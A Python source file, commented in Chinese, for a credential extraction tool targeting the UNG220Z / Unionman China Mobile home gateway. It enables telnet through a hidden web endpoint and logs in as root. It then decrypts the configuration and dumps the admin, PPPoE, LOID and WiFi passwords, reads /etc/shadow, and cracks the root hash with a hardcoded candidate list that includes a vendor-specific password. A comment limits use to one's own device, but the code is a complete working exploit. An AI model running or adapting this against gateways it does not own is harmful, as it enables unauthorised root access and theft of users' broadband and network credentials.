#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
UNG220Z.py —— UNG220Z / Unionman 中国移动网关 凭据提取工具（Windows 单文件版）

基于 prince90s/ung220z-tool (MIT) 的 ung220z.py 改造：
  * 去掉 openssl 命令行依赖，用纯 Python 实现 SHA-256/SHA-512 crypt 校验
    （Windows 上没有 openssl，原版 root 口令破解在这里一定是空转）
  * 修正带 rounds= 参数的 $5$/$6$ 哈希解析
  * 控制台编码兜底，不会因框线/中文符号触发 UnicodeEncodeError
  * 退出时停留，双击 exe 不会一闪而过
  * 日志写到 exe 所在目录，而不是随当前工作目录乱跑
  * 新增逻辑ID（Loid / 注册宽带号）提取，并把结果另存为同目录 ung220z.txt

⚠️ 仅用于你自己的设备：找回自己忘记的管理密码、迁移宽带配置或安全自查。
"""
import argparse
import getpass
import hashlib
import os
import re
import select
import socket
import subprocess
import sys
import time
import unicodedata
import urllib.parse
import urllib.request
import webbrowser

IAC, DONT, DO, WONT, WILL, SB, SE = 255, 254, 253, 252, 251, 250, 240
TELNET_USER = "CMCCAdmin"
TELNET_PW = ""   # 留空则只用你输入的密码尝试，或用 --telnet-password 指定
CFG_ENC = "/userconfig/cfg/db_user_cfg.xml"
CFG_DEC = "/tmp/debug-decry-cfg"
PLACEHOLDER_PSK = "!@#$%12345"
APP_DIR = os.path.dirname(os.path.abspath(sys.executable if getattr(sys, "frozen", False) else __file__))

_logfh = None


def _init_console():
    """Windows 下把标准输出钉成 UTF-8，避免中文在重定向/管道里变 GBK 乱码。"""
    for stream in (sys.stdout, sys.stderr):
        try:
            stream.reconfigure(encoding="utf-8", errors="replace", line_buffering=True)
        except Exception:
            pass


_init_console()


def log(tag, msg):
    line = "[%s] %-6s %s" % (time.strftime("%H:%M:%S"), tag, msg)
    print(line, flush=True)
    if _logfh:
        _logfh.write(line + "\n")
        _logfh.flush()


def dwidth(s):
    return sum(2 if unicodedata.east_asian_width(c) in "WF" else 1 for c in s)


def pad(s, width):
    return s + " " * max(0, width - dwidth(s))


def pause():
    """双击运行时留住窗口。管道/重定向场景直接跳过。"""
    try:
        if sys.stdin and sys.stdin.isatty():
            input("\n按回车键退出…")
    except Exception:
        pass


# ─────────────────────────────── HTTP ───────────────────────────────
def http_get(url, timeout=8):
    req = urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0 Chrome/120"})
    with urllib.request.urlopen(req, timeout=timeout) as r:
        return r.read().decode("utf-8", "replace")


def http_post(url, data, timeout=8):
    req = urllib.request.Request(url, data=data.encode(),
                                 headers={"User-Agent": "Mozilla/5.0 Chrome/120",
                                          "Referer": url})
    with urllib.request.urlopen(req, timeout=timeout) as r:
        return r.status, r.read().decode("utf-8", "replace")


def probe_port(ip, port, timeout=3):
    s = socket.socket()
    s.settimeout(timeout)
    try:
        s.connect((ip, port))
        return True
    except Exception:
        return False
    finally:
        s.close()


def release_session(ip):
    """POST setlang.gch logout=1，释放可能残留的单会话锁。"""
    try:
        st, body = http_post("http://%s/setlang.gch" % ip, "logout=1")
        return st == 200
    except Exception:
        return False


def web_state(ip):
    """ok / busy / down"""
    try:
        body = http_get("http://%s/" % ip, timeout=6)
    except Exception:
        return "down"
    if "其他用户" in body:
        return "busy"
    return "ok"


def unlock_web(ip, tn):
    """kill httpd 清掉单会话锁，父进程 pc 会自动拉起。"""
    pid = None
    for ln in tn.run("ps").splitlines():
        if "httpd" in ln:
            pid = ln.split()[0]
            break
    if not pid:
        log("WARN", "未找到 httpd 进程")
        return False
    log("WARN", "检测到会话锁，重启 httpd (pid %s)" % pid)
    tn.run("kill %s" % pid)
    for _ in range(12):
        time.sleep(1)
        st = web_state(ip)
        if st != "down":
            log("INFO", "httpd 已恢复，Web 状态 → %s" % st)
            return st == "ok"
    return False


def enable_telnet(ip, user, pw, open_browser=True):
    base = "http://%s/" % ip
    raw = "%susr=%s&psw=%s&cmd=1&telnet.gch" % (base, user, pw)
    variants = [
        raw,
        "%susr=%s&psw=%s&cmd=1&telnet.gch" % (base, urllib.parse.quote(user),
                                              urllib.parse.quote(pw, safe="")),
        "%s?usr=%s&psw=%s&cmd=1&telnet.gch" % (base, user, urllib.parse.quote(pw, safe="")),
    ]
    if open_browser:
        try:
            opened = webbrowser.open(raw)
            log("HTTP", "已发送给浏览器%s: %s" % ("" if opened else "（无可用浏览器，改由脚本直连）", raw))
        except Exception as e:
            log("WARN", "浏览器调用失败: %s" % e)
    for url in variants:
        try:
            body = http_get(url)
        except Exception as e:
            log("WARN", "telnet.gch 请求失败: %s" % e)
            continue
        if "Success" in body:
            log("HTTP", "telnet.gch → TelnetSet Success!")
            return True
        txt = re.sub(r"<[^>]+>", " ", body).strip()
        log("HTTP", "telnet.gch → %s" % (txt[:60] if txt else "空响应"))
    return False


# ─────────────────────────────── Telnet ───────────────────────────────
def _parse(buf):
    out, rep, i = bytearray(), bytearray(), 0
    while i < len(buf):
        b = buf[i]
        if b == IAC and i + 1 < len(buf):
            cmd = buf[i + 1]
            if cmd in (DO, DONT, WILL, WONT) and i + 2 < len(buf):
                rep += bytes([IAC, WONT if cmd == DO else DONT, buf[i + 2]])
                i += 3
                continue
            if cmd == SB:
                j = buf.find(bytes([IAC, SE]), i + 2)
                i = (j + 2) if j != -1 else len(buf)
                continue
            i += 2
            continue
        out.append(b)
        i += 1
    return bytes(out).decode("utf-8", "replace"), bytes(rep)


class Telnet:
    def __init__(self, ip, port=23, timeout=8):
        self.s = socket.create_connection((ip, port), timeout=timeout)
        self.s.setblocking(False)
        self.buf = ""

    def _recv(self, timeout):
        r, _, _ = select.select([self.s], [], [], timeout)
        if not r:
            return False
        try:
            data = self.s.recv(8192)
        except BlockingIOError:
            return False
        if not data:
            return False
        txt, rep = _parse(data)
        if rep:
            self.s.sendall(rep)
        self.buf += txt
        return True

    def read_until(self, token, timeout=10):
        end = time.time() + timeout
        while time.time() < end:
            if token in self.buf:
                return self.buf
            self._recv(0.3)
        return self.buf

    def read_until_any(self, tokens, timeout=10):
        end = time.time() + timeout
        while time.time() < end:
            for t in tokens:
                if t in self.buf:
                    return t
            self._recv(0.3)
        return None

    def send(self, line):
        self.s.sendall(line.encode() + b"\r\n")

    def login(self, user, passwords):
        self.read_until("Login:", 8)
        for pw in passwords:
            self.buf = ""
            self.send(user)
            got = self.read_until_any(["Password:", "incorrect"], 8)
            if got != "Password:":
                log("AUTH", "Telnet 用户名 %s 不可用" % user)
                return False
            self.buf = ""
            self.send(pw)
            got = self.read_until_any(["/ #", "incorrect", "Login:"], 8)
            if got == "/ #":
                log("AUTH", "Telnet %s / %s → 登录成功（root）" % (user, pw))
                return True
            log("AUTH", "Telnet %s / %s → refused" % (user, pw))
        return False

    def run(self, cmd, timeout=15):
        self.buf = ""
        self.send(cmd)
        time.sleep(0.35)
        self.send("echo __X__")
        out = self.read_until("__X__", timeout).split("__X__")[0]
        want = cmd.strip()
        lines = []
        for ln in out.splitlines():
            s = ln.strip()
            if not s or s.startswith("/ #") or s == "echo":
                continue
            lines.append(ln.rstrip())
        # 只丢掉「整行就等于命令本身（或 / # 提示符 + 命令）」那一行回显，
        # 不能用子串匹配——否则 `id` 会把 uid=0(root) 这类输出一起吃掉。
        if lines and lines[0].strip() == want:
            lines = lines[1:]
        elif lines and len(lines[0]) <= len(want) + 3 and lines[0].strip().endswith(want):
            lines = lines[1:]
        return "\n".join(lines).strip()

    def close(self):
        try:
            self.s.close()
        except Exception:
            pass


# ─────────────────────────────── 配置解析 ───────────────────────────────
def grab_table(tn, name):
    return tn.run("sed -n '/<Tbl name=\"%s\"/,/<\\/Tbl>/p' %s" % (name, CFG_DEC))


def parse_rows(text):
    rows = []
    for blk in re.findall(r'<Row No="\d+">(.*?)</Row>', text, re.S):
        rows.append(dict(re.findall(r'<DM name="([A-Za-z_0-9]+)" val="([^"]*)"', blk)))
    return rows


def grab_scalar(tn, key):
    out = tn.run("grep -n %s %s | head -3" % (key, CFG_DEC))
    m = re.search(r'<DM name="%s" val="([^"]*)"' % re.escape(key), out)
    return m.group(1) if m else None


# 这些字段名里带 loid 但取的是开关/枚举，不是逻辑ID 本身
LOID_NOISE = ("enable", "switch", "mode", "status", "type", "vlan", "version",
              "flag", "time", "count", "num", "index", "last", "state")

REPORT_LABELS = [("loid", "逻辑ID(Loid)"), ("loid_pwd", "Loid 密码"),
                 ("telnet", "Telnet"), ("web_admin", "Web 超管"),
                 ("web_user", "Web 普通用户"), ("pppoe", "PPPoE 宽带"),
                 ("root", "Linux root")]


def parse_loid(text):
    """从 grep 出来的 <DM name=.. val=..> 里挑出逻辑ID（宽带注册号）。"""
    cands = []
    for name, val in re.findall(r'<DM name="([A-Za-z_0-9]+)" val="([^"]*)"', text):
        low = name.lower()
        if "loid" not in low:
            continue
        if any(n in low for n in LOID_NOISE):
            continue
        v = val.strip()
        if not v or v in ("0", "1", "2"):
            continue
        cands.append((name, v))
    for name, v in cands:            # 名字正好是 Loid / LogicID 的先取
        if name.lower() in ("loid", "logicid", "logicalid"):
            return name, v
    return cands[0] if cands else (None, None)


def find_loid(tn):
    """全库扫 loid 关键字，命中不到再按常见单值键兜底。"""
    name, val = parse_loid(tn.run('grep -i "loid" %s | head -40' % CFG_DEC))
    if val:
        return name, val
    for key in ("Loid", "LOID", "LogicID", "RegAccount"):
        v = grab_scalar(tn, key)
        if v and v.strip():
            return key, v.strip()
    return None, None


def write_report(path, ip, user, creds, wifi, log_path):
    """把本次提取结果另存一份明文清单（默认与 exe 同目录）。"""
    lines = ["UNG220Z 提取结果",
             "时间: %s" % time.strftime("%Y-%m-%d %H:%M:%S"),
             "目标: %s" % ip,
             "登录账户: %s" % user,
             ""]
    for key, lab in REPORT_LABELS:
        if key in creds:
            u, p = creds[key]
            lines.append("%s: %s" % (lab, ("%s / %s" % (u, p)) if u else p))
    for ssid, psk in wifi:
        note = "  (出厂占位)" if psk == PLACEHOLDER_PSK else ""
        lines.append("WiFi %s: %s%s" % (ssid, psk, note))
    lines += ["", "日志: %s" % log_path]
    with open(path, "w", encoding="utf-8", newline="\r\n") as f:
        f.write("\n".join(lines) + "\n")
    return path


# ── 纯 Python 实现的 SHA-256 / SHA-512 crypt（Drepper 规范）──
_CRYPT_B64 = "./0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz"

_SHA256_TRANSPOSE = (
    20, 10, 0, 11, 1, 21, 2, 22, 12, 23, 13, 3, 14, 4, 24, 5,
    25, 15, 26, 16, 6, 17, 7, 27, 8, 28, 18, 29, 19, 9, 30, 31,
)

_SHA512_TRANSPOSE = (
    42, 21, 0, 1, 43, 22, 23, 2, 44, 45, 24, 3, 4, 46, 25, 26,
    5, 47, 48, 27, 6, 7, 49, 28, 29, 8, 50, 51, 30, 9, 10, 52,
    31, 32, 11, 53, 54, 33, 12, 13, 55, 34, 35, 14, 56, 57, 36,
    15, 16, 58, 37, 38, 17, 59, 60, 39, 18, 19, 61, 40, 41, 20,
    62, 63,
)


def _repeat_bytes(digest, length):
    if length <= 0:
        return b""
    return (digest * (length // len(digest) + 1))[:length]


def _crypt_encode(raw):
    """按 crypt 的 ./0-9A-Za-z 表编码：每 3 字节低 6 位优先输出 4 字符。"""
    out = []
    for i in range(0, len(raw), 3):
        chunk = raw[i:i + 3]
        w = chunk[0] | (chunk[1] << 8 if len(chunk) > 1 else 0) | (chunk[2] << 16 if len(chunk) > 2 else 0)
        for _ in range(len(chunk) + 1):
            out.append(_CRYPT_B64[w & 0x3f])
            w >>= 6
    return "".join(out)


def _sha_crypt(password, salt, rounds, sha256):
    H = hashlib.sha256 if sha256 else hashlib.sha512
    dsize = 32 if sha256 else 64
    transpose = _SHA256_TRANSPOSE if sha256 else _SHA512_TRANSPOSE
    pw = password.encode("utf-8")
    sl = salt.encode("ascii")
    rounds = max(1000, min(999999999, rounds))

    b = H(pw + sl + pw).digest()

    a = H(pw + sl)
    a.update(_repeat_bytes(b, len(pw)))
    cnt = len(pw)
    while cnt > 0:
        a.update(b if cnt & 1 else pw)
        cnt >>= 1
    a = a.digest()

    p = _repeat_bytes(H(pw * len(pw)).digest(), len(pw))
    s = H(sl * (16 + a[0])).digest()[:len(sl)]

    c = a
    for i in range(rounds):
        buf = bytearray()
        buf += p if i & 1 else c
        if i % 3:
            buf += s
        if i % 7:
            buf += p
        buf += c if i & 1 else p
        c = H(bytes(buf)).digest()

    return _crypt_encode(bytes(c[i] for i in transpose))


def sha_crypt_verify(password, hashed):
    """校验 $5$（sha256）/ $6$（sha512）crypt 哈希，纯 Python，无 openssl 依赖。"""
    if not hashed.startswith("$"):
        return False
    parts = hashed.split("$")
    if len(parts) < 4:
        return False
    magic = parts[1]
    if magic not in ("5", "6"):
        return False
    rest = parts[2:]
    rounds = 5000
    if rest[0].startswith("rounds="):
        try:
            rounds = int(rest[0].split("=", 1)[1])
        except ValueError:
            return False
        rest = rest[1:]
    if len(rest) < 2:
        return False
    salt, digest = rest[0], rest[1]
    salt = salt[:16]
    calc = _sha_crypt(password, salt, rounds, magic == "5")
    return calc == digest


def crack_root(hashed, candidates):
    if not hashed:
        return None
    for pw in candidates:
        try:
            if sha_crypt_verify(pw, hashed):
                return pw
        except Exception:
            continue
    return None


# ─────────────────────────────── 主流程 ───────────────────────────────
def main():
    global _logfh
    ap = argparse.ArgumentParser(description="UNG220Z 凭据提取")
    ap.add_argument("-i", "--ip", default=None, help="光猫地址，默认 192.168.1.1")
    ap.add_argument("-u", "--user", default=None, help="登录用户名，默认 user")
    ap.add_argument("-p", "--password", default=None, help="登录密码（不填则交互输入）")
    ap.add_argument("--no-browser", action="store_true", help="不调用浏览器，直接 HTTP 请求")
    ap.add_argument("--no-release", action="store_true", help="不尝试释放残留 Web 会话")
    ap.add_argument("--telnet-user", default=TELNET_USER, help="Telnet 用户名，默认 CMCCAdmin")
    ap.add_argument("--telnet-password", default=None, help="Telnet 口令（部分机型与 Web 口令不同）")
    ap.add_argument("--unlock", action="store_true", help="Web 被会话锁占住时，重启 httpd 解锁")
    a = ap.parse_args()

    logfile = os.path.join(APP_DIR, "ung220z_%s.log" % time.strftime("%Y%m%d_%H%M%S"))
    _logfh = open(logfile, "w", encoding="utf-8")

    # ── 交互提示：先说用户名，再说密码 ──
    print()
    print("  ※ 用户名和密码通常印在光猫【背面贴纸】上（S/N 标签）")
    print("    形如「用户名：user   密码：xxxxxxxx」，把光猫翻过来就能看到")
    print(flush=True)

    ip = (a.ip or "").strip() or input("① 光猫地址 [192.168.1.1]: ").strip() or "192.168.1.1"
    user = (a.user or "").strip() or input("② 用户名 [user]: ").strip() or "user"

    if a.password:
        pw = a.password.strip()
    else:
        print("③ 密码（输入时不显示）", flush=True)
        if sys.stdin.isatty():
            pw = getpass.getpass("   密码: ").strip()
        else:
            pw = input("   密码: ").strip()

    if not pw:
        log("WARN", "密码为空，退出")
        print("\n没有输入密码，已退出。密码印在光猫背面的贴纸上。")
        return 1

    log("INFO", "会话开始  目标=%s  账户=%s" % (ip, user))
    log("INFO", "日志文件 %s" % os.path.abspath(logfile))

    log("PROBE", "TCP 80/%s → %s" % (ip, "open" if probe_port(ip, 80) else "closed"))
    if not probe_port(ip, 80):
        log("WARN", "网关不可达，检查地址与网络")
        return 2

    if not a.no_release:
        log("INFO", "释放残留 Web 会话 → %s" % ("ok" if release_session(ip) else "skip"))

    log("INFO", "补全 URL: http://%s/usr=%s&psw=***&cmd=1&telnet.gch" % (ip, user))
    enable_telnet(ip, user, pw, open_browser=not a.no_browser)

    log("PROBE", "nc -zv %s 23 → %s" % (ip, "succeeded" if probe_port(ip, 23) else "timed out"))
    if not probe_port(ip, 23):
        log("WARN", "23 端口未开放（密码可能已轮换，重跑脚本）")
        return 3

    tn = Telnet(ip)
    cands = [x for x in (TELNET_PW, getattr(a, "telnet_password", None)) if x]
    if pw not in cands:
        cands.append(pw)
    if not tn.login(a.telnet_user, cands):
        log("WARN", "Telnet 登录失败，终止")
        tn.close()
        return 4

    if a.unlock or web_state(ip) == "busy":
        st = web_state(ip)
        log("PROBE", "Web 状态 → %s" % st)
        if st == "busy":
            unlock_web(ip, tn)

    log("SHELL", "id → %s" % tn.run("id"))
    log("SHELL", "uname -a → %s" % tn.run("uname -a"))
    log("INFO", "Web 会话全程未占用（避免管理页被锁）")

    tn.run("sidbg 1 DB decry %s" % CFG_ENC)
    if not tn.run("ls %s" % CFG_DEC).strip():
        log("WARN", "配置解密失败")
        tn.close()
        return 5
    log("SHELL", "sidbg 1 DB decry %s → %s" % (CFG_ENC, CFG_DEC))

    creds, wifi = {}, []
    for r in parse_rows(grab_table(tn, "DevAuthInfo")):
        lvl = r.get("Level")
        log("DATA", "DevAuthInfo  %-10s / %-18s  Level=%s" % (r.get("User"), r.get("Pass"), lvl))
        creds["web_admin" if lvl == "1" else "web_user"] = (r.get("User"), r.get("Pass"))

    for r in parse_rows(grab_table(tn, "TelnetUser")):
        log("DATA", "TelnetUser   %-10s / %-18s  Type=%s" % (r.get("Username"), r.get("Password"), r.get("Type")))

    ts_pw = grab_scalar(tn, "TS_UPwd")
    if ts_pw:
        log("DATA", "TS_UPwd      %s / %s（实际 Telnet 口令）" % (TELNET_USER, ts_pw))
        creds["telnet"] = (TELNET_USER, ts_pw)

    loid_key, loid = find_loid(tn)
    if loid:
        log("DATA", "Loid         %s（字段 %s，宽带注册号）" % (loid, loid_key))
        creds["loid"] = ("", loid)
        loid_pwd = grab_scalar(tn, "LoidPwd") or grab_scalar(tn, "LoidPass")
        if loid_pwd and loid_pwd.strip() and loid_pwd.strip() != loid:
            log("DATA", "LoidPwd      %s（逻辑ID 口令）" % loid_pwd.strip())
            creds["loid_pwd"] = ("", loid_pwd.strip())
    else:
        log("WARN", "未从配置库中读到 Loid（该固件可能未存明文逻辑ID）")

    for r in parse_rows(grab_table(tn, "WANCPPP")):
        if r.get("UserName"):
            log("DATA", "WANCPPP      %s / %s" % (r["UserName"], r.get("Password")))
            creds["pppoe"] = (r["UserName"], r.get("Password"))

    essid = {}
    for r in parse_rows(grab_table(tn, "WLANCfg")):
        if r.get("ESSID"):
            essid[r.get("ViewName", "")] = r["ESSID"]
    for r in parse_rows(grab_table(tn, "WLANPSK")):
        psk = r.get("KeyPassphrase")
        if not psk:
            continue
        vn = r.get("ViewName", "")
        base_vn = vn.rsplit(".PSK", 1)[0]
        ssid = essid.get(base_vn, vn)
        log("DATA", "WLANPSK      %-22s SSID=%-14s PSK=%s" % (vn, ssid, psk))
        wifi.append((ssid, psk))

    shadow = tn.run("grep root /etc/shadow | head -1")
    m = re.search(r"root:(\$[0-9]\$[^:]+):", shadow)
    if m:
        root_pw = crack_root(m.group(1), ["aDm8H%MdA", "admin", "root", "123456", "CMCCAdmin",
                                          "Admin123", "admin123", "CMCCAdmin@123"])
        if root_pw:
            log("CRACK", "MATCH: %s  (/etc/shadow)" % root_pw)
            creds["root"] = ("root", root_pw)
        else:
            log("DATA", "root 哈希 %s…（常见口令未命中）" % m.group(1)[:32])
            creds["root"] = ("root", m.group(1))
    tn.close()

    # ── 汇总 ──
    print("\n" + "═" * 66)
    print(" 凭据汇总    %s" % ip)
    print("═" * 66)
    for key, lab in REPORT_LABELS:
        if key in creds:
            u, p = creds[key]
            if u:
                print("  %s %s %s" % (pad(lab, 22), pad(u, 14), p))
            else:
                print("  %s %s" % (pad(lab, 22), p))
    for ssid, psk in wifi:
        note = "  (出厂占位)" if psk == PLACEHOLDER_PSK else ""
        print("  %s %s %s%s" % (pad("WiFi " + ssid, 22), pad("", 14), psk, note))
    print("═" * 66)

    report = os.path.join(APP_DIR, "ung220z.txt")
    try:
        write_report(report, ip, user, creds, wifi, os.path.abspath(logfile))
        print(" 结果已另存 %s" % report)
        log("INFO", "结果已另存 → %s" % report)
    except Exception as e:
        log("WARN", "写入 ung220z.txt 失败: %s" % e)

    log("INFO", "完成。口令每 15 分钟轮换，重跑本程序即可取新值")
    if _logfh:
        _logfh.close()
        _logfh = None
    return 0


if __name__ == "__main__":
    rc = 1
    try:
        rc = main()
    except KeyboardInterrupt:
        print("\n已中断")
    except Exception as e:
        print("\n[FATAL] %s: %s" % (type(e).__name__, e))
    finally:
        if _logfh:
            try:
                _logfh.close()
            except Exception:
                pass
        pause()
    sys.exit(rc)
